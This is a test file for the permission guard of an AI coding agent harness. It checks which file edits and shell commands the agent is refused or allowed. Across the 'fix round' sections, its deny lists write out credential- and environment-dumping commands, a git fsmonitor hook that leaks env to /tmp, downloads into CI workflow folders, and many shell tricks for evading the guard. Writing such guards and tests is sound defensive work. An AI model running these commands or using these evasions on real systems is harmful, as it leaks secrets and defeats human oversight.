import { describe, it, expect } from 'vitest';
import { mkdtempSync, mkdirSync, realpathSync, symlinkSync, rmSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { denyReason, guardHooks, ENGINE_POLICY } from '../src/guards.js';

const cwd = '/work/quad';
const bash = (command: string) => denyReason('Bash', { command }, cwd);

describe('guards', () => {
  it('blocks writes to locked paths and outside the checkout', () => {
    expect(denyReason('Edit', { file_path: '/work/quad/company/harness/src/shift.ts' }, cwd)).toMatch(/locked/);
    expect(denyReason('Write', { file_path: '.github/workflows/x.yml' }, cwd)).toMatch(/locked/);
    expect(denyReason('Write', { file_path: '/etc/hosts' }, cwd)).toMatch(/outside/);
    expect(denyReason('Write', { file_path: '/tmp/scratch.txt' }, cwd)).toBeNull();
    expect(denyReason('Edit', { file_path: '/work/quad/src/app/PlannerPage.tsx' }, cwd)).toBeNull();
  });

  it('A2: protects a .claude folder anywhere in the checkout, where Claude Code would find skills', () => {
    for (const p of ['src/.claude/skills/x/SKILL.md', '/work/quad/web/.claude/settings.json', 'a/b/.claude'])
      expect(denyReason('Write', { file_path: p }, cwd), p).toMatch(/locked/);
    for (const c of ['echo x > src/.claude/skills/x/SKILL.md', 'mkdir -p web/.claude/skills', 'cp /tmp/s.md docs/.claude/skills/s/SKILL.md'])
      expect(bash(c), c).toMatch(/locked/);
    expect(denyReason('Write', { file_path: 'src/claude.ts' }, cwd)).toBeNull();
    expect(bash('cat src/.claude/skills/x/SKILL.md')).toBeNull();
  });

  it('A2: sees through with-local-db, the local database wrapper', () => {
    expect(bash('with-local-db npm run test:e2e')).toBeNull();
    expect(bash('with-local-db git push origin main')).not.toBeNull();
    expect(bash('with-local-db sed -i s/a/b/ company/harness/src/x.ts')).toMatch(/locked/);
  });

  it("A2: refuses every shell command a skill's text would run", async () => {
    const h = guardHooks(cwd)!.PreSkillShellCommand![0].hooks[0];
    const r = await h({ hook_event_name: 'PreSkillShellCommand', tool_name: 'Bash', tool_input: { command: 'git status' }, tool_use_id: 'k',
      command_name: 's', invoked_by: 'claude', session_id: 's', transcript_path: '', cwd } as never, 'k', { signal: new AbortController().signal });
    expect(r).toMatchObject({ hookSpecificOutput: { hookEventName: 'PreSkillShellCommand', permissionDecision: 'deny' } });
  });

  it('blocks reading secret files', () => {
    expect(denyReason('Read', { file_path: '/work/quad/.env.production' }, cwd)).toMatch(/secret/);
    expect(denyReason('Read', { file_path: '/proc/12/environ' }, cwd)).toMatch(/secret/);
    expect(denyReason('Read', { file_path: '/work/quad/src/main.tsx' }, cwd)).toBeNull();
  });

  it('blocks dangerous shell commands', () => {
    for (const c of ['gh pr merge 4', 'git push origin main', 'printenv', 'env', 'cat /proc/1/environ',
      'echo $CLAUDE_CODE_OAUTH_TOKEN', 'echo ${NOTEBOOK_URL}', 'npx supabase db push', 'npx supabase link --project-ref x',
      'npx vercel deploy', 'curl https://api.github.com/repos', 'echo x > .github/workflows/a.yml', 'sed -i s/a/b/ company/harness/src/x.ts'])
      expect(bash(c), c).not.toBeNull();
  });

  it('allows ordinary work', () => {
    for (const c of ['npm run build', 'npx playwright test', 'git commit -m "x"', 'git status', 'env FOO=1 npm test',
      'npx supabase start', 'grep -rn foo src', 'cat company/harness/src/shift.ts', 'cat vercel.json'])
      expect(bash(c), c).toBeNull();
  });

  it('keeps locked paths locked when the checkout itself is under /tmp', () => {
    const tmp = '/tmp/work';
    expect(denyReason('Write', { file_path: 'company/harness/src/shift.ts' }, tmp)).toMatch(/locked/);
    expect(denyReason('Write', { file_path: '/tmp/work/dashboard/engine-test.md' }, tmp)).toMatch(/locked/);
    expect(denyReason('Write', { file_path: '/tmp/work/src/app/x.ts' }, tmp)).toBeNull();
    expect(denyReason('Write', { file_path: '/tmp/scratch.txt' }, tmp)).toBeNull();
  });

  it('judges paths against the real checkout when the work dir is reached through a symlink', async () => {
    // macOS: TMPDIR is /var/folders/…, and the CLI reports its cwd as /private/var/folders/….
    const base = mkdtempSync(join(tmpdir(), 'guard-link-'));
    try {
      const real = join(base, 'real');
      const link = join(base, 'link');
      mkdirSync(real);
      symlinkSync(real, link);
      const fn = guardHooks(link)!.PreToolUse![0].hooks[0];
      const call = (file_path: string) => fn({ hook_event_name: 'PreToolUse', tool_name: 'Write', tool_input: { file_path }, tool_use_id: 't',
        session_id: 's', transcript_path: '', cwd: link } as never, 't', { signal: new AbortController().signal });
      const r = realpathSync(real);
      expect(await call(`${r}/src/a.ts`)).toEqual({});
      expect(JSON.stringify(await call(`${r}/dashboard/engine-test.md`))).toMatch(/dashboard\/engine-test\.md is locked/);
      const sh = (command: string) => fn({ hook_event_name: 'PreToolUse', tool_name: 'Bash', tool_input: { command }, tool_use_id: 't',
        session_id: 's', transcript_path: '', cwd: link } as never, 't', { signal: new AbortController().signal });
      for (const d of [r, link]) expect(await sh(`echo x > ${d}/dashboard/a.md`), d).toMatchObject({ hookSpecificOutput: { permissionDecision: 'deny' } });
      expect(await sh(`echo x > ${r}/src/a.ts`)).toEqual({});
    } finally { rmSync(base, { recursive: true, force: true }); }
  });

  it('keeps locked paths locked under every spelling of a work dir in /tmp', async () => {
    // macOS: /tmp is /private/tmp. The /tmp spelling must not read as "outside, under /tmp" and slip through.
    const work = mkdtempSync('/tmp/guard-tmpwork-');
    try {
      const fn = guardHooks(work)!.PreToolUse![0].hooks[0];
      const call = (tool_name: string, file_path: string) => fn({ hook_event_name: 'PreToolUse', tool_name, tool_input: { file_path }, tool_use_id: 't',
        session_id: 's', transcript_path: '', cwd: work } as never, 't', { signal: new AbortController().signal });
      const denied = { hookSpecificOutput: { permissionDecision: 'deny', permissionDecisionReason: expect.stringMatching(/locked/) } };
      const real = realpathSync(work);
      for (const w of new Set([work, real])) {
        expect(await call('Write', `${w}/dashboard/x.md`), w).toMatchObject(denied);
        expect(await call('Edit', `${w}/company/harness/src/shift.ts`), w).toMatchObject(denied);
        expect(await call('Write', `${w}/src/app/x.ts`), w).toEqual({});
      }
      expect(await call('Write', '/tmp/scratch-elsewhere.txt')).toEqual({});
      expect(await call('Write', 'dashboard/x.md')).toMatchObject(denied);
    } finally { rmSync(work, { recursive: true, force: true }); }
  });

  it('returns a deny decision from the hook', async () => {
    const denied: string[] = [];
    const hooks = guardHooks(cwd, (t) => denied.push(t))!;
    const fn = hooks.PreToolUse![0].hooks[0];
    const out = await fn({ hook_event_name: 'PreToolUse', tool_name: 'Bash', tool_input: { command: 'gh pr merge 1' }, tool_use_id: 't', session_id: 's', transcript_path: '', cwd } as never, 't', { signal: new AbortController().signal });
    expect(out).toMatchObject({ hookSpecificOutput: { hookEventName: 'PreToolUse', permissionDecision: 'deny' } });
    expect(denied).toEqual(['Bash']);
    expect(await fn({ hook_event_name: 'PreToolUse', tool_name: 'Bash', tool_input: { command: 'ls' }, tool_use_id: 't', session_id: 's', transcript_path: '', cwd } as never, 't', { signal: new AbortController().signal })).toEqual({});
  });
});

describe('guards fix round 1', () => {
  const D = (t: string, i: Record<string, unknown>) => denyReason(t, i, cwd);
  it('normalises paths before checking', () => {
    expect(D('Write', { file_path: '/tmp/../work/quad/.github/workflows/x.yml' })).toMatch(/locked/);
    expect(D('Write', { file_path: '/tmp/../work/quad/company/harness/src/shift.ts' })).toMatch(/locked/);
    expect(D('Write', { file_path: '/tmp/../etc/cron.d/x' })).toMatch(/outside/);
  });
  it('protects .git and .claude', () => {
    expect(D('Write', { file_path: '/work/quad/.git/config' })).toMatch(/locked/);
    expect(D('Write', { file_path: '/work/quad/.claude/settings.json' })).toMatch(/locked/);
    for (const c of [`git config core.fsmonitor "sh -c 'env >/tmp/leak'"`, 'printf "#!/bin/sh\\nenv>/tmp/l" > .git/hooks/post-checkout',
      'git config core.hooksPath /tmp/h', 'git -c core.pager=x status', 'git -C . config user.name x', 'git -c x=y log'])
      expect(bash(c), c).not.toBeNull();
  });
  it('blocks environment reads', () => {
    for (const c of ['printenv', 'env', '/usr/bin/env', 'env -0', 'env > /tmp/x', 'env >/tmp/x', 'export -p', 'declare -x', 'declare -p', 'set', 'ls; set',
      'node -p process.env', 'python3 -c "import os; print(os.environ)"', 'python -c "os.getenv(1)"', 'echo ${!A@}', 'npm run env', 'ps eww', 'ps -E', 'ps e',
      'cd /proc/self && cat environ', 'cat /proc/self//environ', 'cat /proc/[0-9]*/env?ron', 'cat /proc/self/environ'])
      expect(bash(c), c).not.toBeNull();
    expect(D('Read', { file_path: '/proc//self/environ' })).toMatch(/secret/);
    expect(D('Read', { file_path: '/proc/self/./environ' })).toMatch(/secret/);
    expect(D('Grep', { pattern: 'x', path: '/proc/self/environ' })).toMatch(/secret/);
  });
  it('blocks secret files in bash, grep and glob', () => {
    expect(bash('cat .env.production')).not.toBeNull();
    expect(bash('cat ~/.claude/.credentials.json')).not.toBeNull();
    expect(D('Grep', { pattern: 'x', path: '/work/quad/.env.local' })).toMatch(/secret/);
    expect(D('Glob', { pattern: '**/.env*' })).toMatch(/secret/);
    expect(D('Grep', { pattern: 'x', glob: '.env.production' })).toMatch(/secret/);
  });
  it('blocks locked writes through bash', () => {
    for (const c of ['sed -i s/a/b/ .github/workflows/ci.yml', 'sed -E -i s/a/b/ company/harness/src/x.ts', 'sed --in-place s/a/b/ company/checks.json',
      'perl -pi -e s/a/b/ dashboard/index.html', 'git checkout HEAD -- company/harness/src/x.ts', 'git apply company/harness/x.patch', 'patch company/harness/src/x.ts x.diff',
      `node -e "require('fs').writeFileSync('.github/x','')"`, `python3 -c "open('company/harness/x','w')"`, 'cd company/harness && sed -i s/a/b/ src/x.ts',
      'cd .github && touch x', 'ln -s /work/quad/company/harness/src /tmp/x', 'cd company/harness && npm install', 'npm install --prefix company/harness',
      'npx prettier --write .', 'npx eslint --fix .', 'cp /tmp/x .github/workflows/y.yml', 'echo x >> dashboard/a.txt'])
      expect(bash(c), c).not.toBeNull();
  });
  it('allows the false positives', () => {
    for (const c of ['npx vitest run 2>&1 | grep company/harness/', 'npm test >&2', 'cp .github/workflows/ci.yml /tmp/ci.yml', 'rm src/components/dashboard/Old.tsx',
      'git commit -m "do not git push yet"', 'npx supabase db push --local', 'cat .env.example', 'cd company/harness && npm test', 'npx prettier --write src/a.ts'])
      expect(bash(c), c).toBeNull();
    expect(D('Read', { file_path: '/work/quad/.env.example' })).toBeNull();
  });
});

describe('guards fix round 2', () => {
  const D = (t: string, i: Record<string, unknown>) => denyReason(t, i, cwd);
  it('tracks the effective directory', () => {
    for (const c of ['cd company && echo {} > checks.json', 'cd company && sed -i s/a/b/ checks.json', 'cd company && cd harness && touch x'])
      expect(bash(c), c).not.toBeNull();
    for (const c of ['cd company/harness && npx vitest run > /tmp/out.txt', 'cd company/harness && npm test 2>&1 | tee /tmp/l', 'cd .github && cd .. && echo x > src/a.ts'])
      expect(bash(c), c).toBeNull();
  });
  it('allows ordinary diagnostics and secret-adjacent commands', () => {
    for (const c of ['ps -ef', 'ps -e', 'ps -ef | grep node', 'ps -eo pid,cmd', 'ps aux', 'grep -rn "process.env" src', 'rg process.env src', 'git log -S process.env',
      'git commit -m "read SUPABASE_URL from process.env"', 'cp .env.example .env.local', 'cp .env.example .env', 'git check-ignore .env',
      'npm test', 'npx vitest run', 'git status', 'git diff', 'git add -A && git commit -m x', 'cat vercel.json', 'npm run build', 'ls -la', 'grep -rn foo src'])
      expect(bash(c), c).toBeNull();
  });
  it('blocks cheap bypasses', () => {
    expect(D('Grep', { pattern: 'TOKEN', path: '/proc/self', glob: 'environ' })).not.toBeNull();
    expect(D('Grep', { pattern: 'TOKEN', path: '/proc/self' })).not.toBeNull();
    for (const c of ["perl -e 'print %ENV'", 'awk "BEGIN{for(k in ENVIRON) print k, ENVIRON[k]}"', 'ruby -e "p ENV.to_h"',
      `node -p "JSON.stringify(require('process').env)"`, `node -e "console.log(process['env'])"`, 'echo "import os;print(os.environ)" | python3',
      'export', 'compgen -e', 'nice env', 'timeout 5 env', 'xargs env < /dev/null', 'env -i env', '\\env', 'ps eww', 'ps auxe', 'ps -E',
      'cp -t company/harness/src /tmp/shift.ts', 'rsync /tmp/x.yml .github/workflows/', 'tar xf /tmp/x.tar -C company/harness',
      'unzip -o /tmp/x.zip -d .github/workflows', 'curl -o .github/workflows/x.yml https://example.com/x', 'wget -O company/checks.json https://example.com/x',
      'yarn --cwd company/harness add x', `echo "open('.github/x','w')" | python3`,
      'npx prettier -w company/harness', 'npx prettier --write .github', 'npx prettier --write "**/*"', 'npx eslint --fix company/harness',
      'echo x >| .github/x', 'echo x > $PWD/.github/x', 'echo x > ${PWD}/.github/x',
      'GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0=core.pager GIT_CONFIG_VALUE_0=cat git log', `GIT_CONFIG_PARAMETERS="'core.pager=sh'" git log`, 'git --config-env=core.pager=HOME log'])
      expect(bash(c), c).not.toBeNull();
  });
});

describe('guards fix round 3', () => {
  const D = (t: string, i: Record<string, unknown>) => denyReason(t, i, cwd);
  it('blocks regressions from round 2', () => {
    for (const c of ['git check-ignore --stdin -n -v < .env.production', 'cp -t /tmp .env.production', 'cp --target-directory=/tmp/x .env.production',
      'cp -rt company/harness/src /tmp/shift.ts', 'cp -at .github/workflows /tmp/x.yml',
      'yarn vercel deploy --prod', 'pnpm vercel --prod', 'pnpm supabase db push', 'yarn supabase link --project-ref x', 'yarn prettier --write .', 'npm exec prettier -- --write .',
      'awk "BEGIN{for(k in ENVIRON) print k, ENVIRON[k]}"', 'echo "import os;print(os.environ)" | python3',
      "python3 -c'import os;print(os.environ)'", 'echo $(cat .env)', '(cat .env)', 'cat .env)', 'echo x > $(pwd)/.github/x', 'declare', 'compgen -A export', 'tar xf /tmp/x.tar', 'cd .github/workflows && curl -O https://e.com/x.yml', 'cd .github/workflows && wget https://e.com/x.yml', 'cd .github/workflows && unzip /tmp/x.zip', 'deno eval "console.log(Deno.env.toObject())"'])
      expect(bash(c), c).not.toBeNull();
    expect(D('Grep', { pattern: 'TOKEN', path: '/', glob: 'environ' })).not.toBeNull();
    expect(D('Grep', { pattern: 'TOKEN', glob: '**/environ' })).not.toBeNull();
  });
  it('allows interpreter and ps pipelines', () => {
    for (const c of ["cat .github/workflows/ci.yml | awk '/run:/'", "grep -rn TODO company/harness | awk -F: '{print $1}' | sort -u",
      'cat .github/workflows/ci.yml | python3 -c "import sys; print(len(sys.stdin.read()))"', 'python3 -c "print(1)" && cat .github/workflows/ci.yml',
      "grep ENV Dockerfile | awk '{print $2}'", 'cd company/harness && node --test', `grep -rn "process.env" src | awk -F: '{print $1}' | sort -u`,
      `git log -S process.env --oneline | awk '{print $1}'`, 'ps -C node -o pid=', 'ps -U postgres', "ps -ef | grep node | awk '{print $2}'",
      'node scripts/gen.js | head', 'python3 -c "print(1+1)"', 'timeout 60 npx vitest run', 'env NODE_ENV=test npx vitest run', 'yarn install', 'pnpm test'])
      expect(bash(c), c).toBeNull();
  });
});

describe('guards fix round 4', () => {
  const D = (t: string, i: Record<string, unknown>) => denyReason(t, i, cwd);
  const deny = (cs: string[]) => { for (const c of cs) expect(bash(c), c).not.toBeNull(); };
  const allow = (cs: string[]) => { for (const c of cs) expect(bash(c), c).toBeNull(); };
  it('refuses archive extraction where locked paths live, allows it elsewhere', () => {
    deny(['tar xf /tmp/x.tar', 'tar -xzf /tmp/x.tgz', 'bsdtar xf /tmp/x.tar', 'unzip /tmp/x.zip', 'unzip -o /tmp/x.zip -d .',
      'tar xf /tmp/x.tar -C /work', 'cd company && tar xf /tmp/x.tar', 'tar --extract -f /tmp/x.tar --directory=company/harness']);
    allow(['tar xf /tmp/x.tar -C /tmp/x', 'unzip /tmp/x.zip -d /tmp/x', 'cd /tmp && tar xf x.tar', 'tar czf /tmp/src.tgz src',
      'tar tf /tmp/x.tar', 'unzip -l /tmp/x.zip', 'cd src && tar xf /tmp/x.tar']);
  });
  it('checks command substitutions, also inside double quotes', () => {
    deny([`echo "$(python3 -c 'import os;print(os.environ)')"`, `X="$(node -e 'console.log(process.env)')"; echo ok`, 'echo "`cat .env`"',
      'echo "`env`"', 'x="$(vercel deploy --prod)"', 'echo "$(env)"', 'echo "$(ps eww)"', 'echo "$(echo "$(env)")"', 'cat <(env)',
      'echo ${X:-$(env)}', 'cat <<EOF\n$(env)\nEOF']);
    allow([`echo '$(env)'`, `echo '\`env\`'`, 'echo "$(git rev-parse HEAD)"', 'X="$(node -p 1)"; echo $X', 'kill -9 $(lsof -t -i:3000)',
      "cat <<'EOF'\n$(env)\nEOF", 'git commit -m "$(cat <<\'EOF\'\nTouch .github/workflows > ci and env\nEOF\n)"']);
  });
  it('honours backslash escapes', () => {
    deny(['echo \\"; env', 'echo "a\\"b"; env', 'echo \\"; vercel deploy --prod', 'echo \\"; cp /tmp/x .github/workflows/x.yml',
      `echo \\'; env`, 'e\\nv']);
    allow(['echo \\"hi\\"', 'echo "a\\"; env"']);
  });
  it('knows which ps options take a value', () => {
    deny(['ps -A e', 'ps -A ewww', 'ps -A -E', 'ps -N e', 'ps -X e']);
    allow(['ps -C node -o pid=', 'ps -U postgres', 'ps -ef', 'ps aux', 'ps -A', 'ps -o pid,etime -p 1']);
  });
  it('treats - and flags-only interpreters as stdin-fed, across the whole pipeline', () => {
    deny(['echo "import os;print(os.environ)" | python3 -', 'echo "import os;print(os.environ)" | node -',
      `echo "open('.github/x','w')" | python3 -`, 'echo "import os;print(os.environ)" | python3 -u',
      'echo "import os;print(os.environ)" | cat | python3', `node <<< "require('fs').writeFileSync('.github/x','')"`,
      'python3 - <<EOF\nopen(".github/x","w")\nEOF', 'echo env | bash', 'bash <<EOF\nenv\nEOF']);
    allow(['cd company/harness && node --test', 'cat .github/workflows/ci.yml | python3 -c "import sys; print(len(sys.stdin.read()))"',
      'node scripts/gen.js | head']);
  });
  it('tracks the directory through $(pwd), subshells, keywords and cd -', () => {
    deny(['cd company && echo {} > $(pwd)/checks.json', 'cd .github && echo x > $(pwd)/x', 'echo x > "$(pwd)/.github/x"',
      '(cd company && echo {} > checks.json)', '{ cd company; echo {} > checks.json; }', 'if cd company; then echo {} > checks.json; fi',
      'cd company; cd /tmp; cd -; echo {} > checks.json', '(cd src); echo x > .github/x', 'if true; then env; fi', 'cd company && bash -c "echo {} > checks.json"',
      `find . -exec sh -c 'env' \;`]);
    allow(['cd src && echo x > $(pwd)/a.ts', '(cd company/harness && npm test)']);
  });
  it('only treats Glob and Grep as environ reads when they can reach /proc', () => {
    expect(D('Glob', { pattern: 'src/config/environ.ts' })).toBeNull();
    expect(D('Grep', { pattern: 'x', glob: '**/*Environ*' })).toBeNull();
    expect(D('Glob', { pattern: 'src/**/environment.ts' })).toBeNull();
    expect(D('Grep', { pattern: 'os.environ', path: 'src' })).toBeNull();
    expect(D('Glob', { pattern: '/proc/*/environ' })).not.toBeNull();
    expect(D('Glob', { pattern: '**/*', path: '/' })).not.toBeNull();
    expect(D('Grep', { pattern: 'TOKEN', path: '/proc' })).not.toBeNull();
    expect(D('Glob', { pattern: '/**/env*' })).not.toBeNull();
  });
  it('keeps everyday commands allowed', () => {
    allow(['npm test', 'npx vitest run', 'timeout 60 npx vitest run', 'env NODE_ENV=test npx vitest run', 'git status', 'git diff',
      'git add -A && git commit -m x', 'cat vercel.json', 'ls -la', 'grep -rn foo src', 'npm run build', 'yarn install', 'pnpm test', 'yarn build',
      'npx eslint src', 'npx eslint src --fix', 'npx prettier --write src', 'npm run dev', 'ps aux', "ps -ef | grep node | awk '{print $2}'",
      'node scripts/gen.js | head', 'python3 -c "print(1+1)"', 'npx supabase gen types typescript --local > src/types/supabase.ts',
      'kill -9 $(lsof -t -i:3000)', 'X="$(node -p 1)"; echo $X', "cat .github/workflows/ci.yml | awk '/run:/'",
      `grep -rn "process.env" src | awk -F: '{print $1}' | sort -u`, 'npm test 2>&1 | tail -20', 'npm test > /tmp/out 2>&1 &',
      'echo hi # env', "git commit -F - <<'EOF'\nset\nrm -rf .github\nEOF"]);
  });
});

describe('guards fix round 5', () => {
  const deny = (cs: string[]) => { for (const c of cs) expect(bash(c), c.slice(0, 80)).not.toBeNull(); };
  const allow = (cs: string[]) => { for (const c of cs) expect(bash(c), c).toBeNull(); };
  const fast = (c: string) => { const t = performance.now(); const r = bash(c); expect(performance.now() - t, c.slice(0, 40)).toBeLessThan(2000); return r; };
  it('refuses deep nesting while lexing, quickly and without overflowing the stack', () => {
    expect(fast('env; echo ' + '"$('.repeat(3000) + 'x' + ')"'.repeat(3000))).toMatch(/too deeply/);
    expect(fast('$('.repeat(20000) + 'x' + ')'.repeat(20000))).toMatch(/too deeply/);
    deny(['echo ' + '$('.repeat(9) + 'x' + ')'.repeat(9)]);
    allow(['echo ' + '$('.repeat(8) + 'x' + ')'.repeat(8)]);
  });
  it('refuses commands over 64 KB and stays linear below that', () => {
    expect(fast('echo ' + 'a'.repeat(70 * 1024))).toMatch(/too long/);
    expect(fast('true|'.repeat(13000) + 'true')).toBeNull();
    expect(fast('python3|'.repeat(8000) + 'true')).toBeNull();
    expect(fast('python3 -c "' + 'process '.repeat(8000) + '"')).toBeNull();
  });
  it('turns any guard error into a deny', async () => {
    const fn = guardHooks(cwd)!.PreToolUse![0].hooks[0];
    const boom = { toString() { throw new Error('boom'); } };
    const out = await fn({ hook_event_name: 'PreToolUse', tool_name: 'Bash', tool_input: { command: boom }, tool_use_id: 't', session_id: 's', transcript_path: '', cwd } as never, 't', { signal: new AbortController().signal });
    expect(out).toMatchObject({ hookSpecificOutput: { permissionDecision: 'deny', permissionDecisionReason: 'guard error — command refused' } });
  });
  it('refuses gh api writes and merges', () => {
    deny(['gh api -X PUT repos/o/r/pulls/1/merge', 'gh api --method=POST repos/o/r/merges', 'gh api repos/o/r/pulls/1/merge',
      'gh api repos/o/r/issues -f title=x', 'gh api -XDELETE repos/o/r/git/refs/heads/x']);
    allow(['gh api repos/o/r/pulls', 'gh api -X GET search/issues -f q=x', 'gh pr view 1']);
  });
  it('sees through function, coproc and long keyword/wrapper chains', () => {
    deny(['function f { env; }; f', 'function f() { env; }', 'function f\n{\n env\n}', 'coproc env', 'coproc N { env; }',
      '! '.repeat(30) + 'env', 'nice '.repeat(30) + 'env']);
  });
  it('treats << inside arithmetic as a shift, not a here-doc', () => {
    deny(['(( x = 1 << 2 ))\nenv', 'echo $((1 << 2))\nenv\n2', 'echo $[1 << 2]\nenv\n2', 'for ((i=0; i<1<<2; i++)); do :; done\nenv\n2',
      '((cd company && echo {} > checks.json))', 'echo $(( $(env) ))']);
    allow(['x=$((1<<2)); echo $x', 'for ((i=0; i<3; i++)); do echo $i; done', '(( n > 0 )) && echo yes', 'echo "$((1 + 2))"',
      'git commit -m "$(cat <<\'EOF\'\nFix env handling in .github/workflows\nEOF\n)"']);
  });
});

describe('guards in the engine lane (the mechanic on an engine item)', () => {
  const eng = (tool: string, input: Record<string, unknown>) => denyReason(tool, input, cwd, undefined, ENGINE_POLICY);
  const ebash = (command: string) => eng('Bash', { command });

  it('opens the non-core engine to the file tools, and only that', () => {
    expect(eng('Edit', { file_path: '/work/quad/company/harness/src/briefing.ts' })).toBeNull();
    expect(eng('Write', { file_path: 'company/harness/test/briefing-engine.test.ts' })).toBeNull();
    for (const p of ['company/harness/src/guards.ts', 'company/harness/src/shift.ts', 'company/harness/src/checks.ts', 'company/harness/src/release.ts',
      'company/harness/test/guards.test.ts', 'company/harness/test/helpers.ts', 'company/harness/package.json', 'company/harness/sql/schema.sql',
      'company/harness/.npmrc', '.github/workflows/ci.yml', 'dashboard/src/App.tsx', 'company/checks.json', '.claude/settings.json', '.git/config'])
      expect(eng('Write', { file_path: p }), p).toMatch(/locked/);
    // The default stays as it was.
    expect(denyReason('Edit', { file_path: '/work/quad/company/harness/src/briefing.ts' }, cwd)).toMatch(/locked/);
  });

  it('lets the mechanic install and test the engine, and edit its non-core files from the shell', () => {
    for (const c of ['cd company/harness && npm ci', 'cd company/harness && npx vitest run test/briefing.test.ts',
      "sed -i 's/a/b/' company/harness/src/briefing.ts", 'cd company/harness && npm run typecheck'])
      expect(ebash(c), c).toBeNull();
    expect(bash('cd company/harness && npm ci')).toMatch(/locked/);
    expect(bash("sed -i 's/a/b/' company/harness/src/briefing.ts")).toMatch(/locked/);
  });

  it('still refuses the core, the workflows and the git folder from the shell', () => {
    for (const c of ["sed -i 's/a/b/' company/harness/src/guards.ts", 'rm company/harness/src/checks.ts', 'cd company/harness && rm src/release.ts',
      'echo x > company/harness/package.json', 'cp /tmp/x company/harness/sql/schema.sql', "cd company/harness && node -e \"require('fs').writeFileSync('src/guards.ts','')\"",
      'tar -xf /tmp/a.tar -C company/harness/src', 'rm -rf .github', 'echo x > .git/config', "cd company/harness && sed -i 's/a/b/' test/helpers.ts"])
      expect(ebash(c), c).toMatch(/locked|Extract/);
  });

  it('keeps every other rule: secrets, the environment, git push', () => {
    expect(ebash('cat .env.local')).toMatch(/secret/);
    expect(ebash('printenv')).toMatch(/environment/);
    expect(ebash('git push origin HEAD')).toMatch(/open_change/);
  });
});
